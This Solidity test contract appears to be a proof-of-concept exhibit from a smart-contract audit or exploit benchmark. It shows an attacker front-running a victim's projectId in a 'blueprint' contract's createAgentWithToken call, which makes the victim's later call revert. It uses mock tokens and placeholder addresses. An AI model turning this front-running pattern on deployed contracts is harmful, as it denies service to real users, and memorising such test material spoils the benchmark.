// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_295_L10_r3 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    bytes32 constant P_BEFORE = keccak256("before-project");
    bytes32 constant P_VICTIM = keccak256("victim-project");
    bytes4 constant CREATE_AGENT_WITH_TOKEN =
        bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("amount", 100e18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // before probe: legitimate victim agent creation with a fresh projectId
        bytes memory dataBefore = abi.encodeWithSelector(
            CREATE_AGENT_WITH_TOKEN, P_BEFORE, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // attack: attacker frontruns victim's intended projectId
        bytes memory dataAttack = abi.encodeWithSelector(
            CREATE_AGENT_WITH_TOKEN, P_VICTIM, "attackerProposal", address(0), "attackerServer", address(mockToken)
        );
        vm.prank(ATTACKER);
        (bool okAttack, ) = address(blueprint).call(dataAttack);
        assertTrue(okAttack, "attack failed");

        // after probe: victim's fresh operation with P_VICTIM now reverts
        bytes memory dataAfter = abi.encodeWithSelector(
            CREATE_AGENT_WITH_TOKEN, P_VICTIM, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
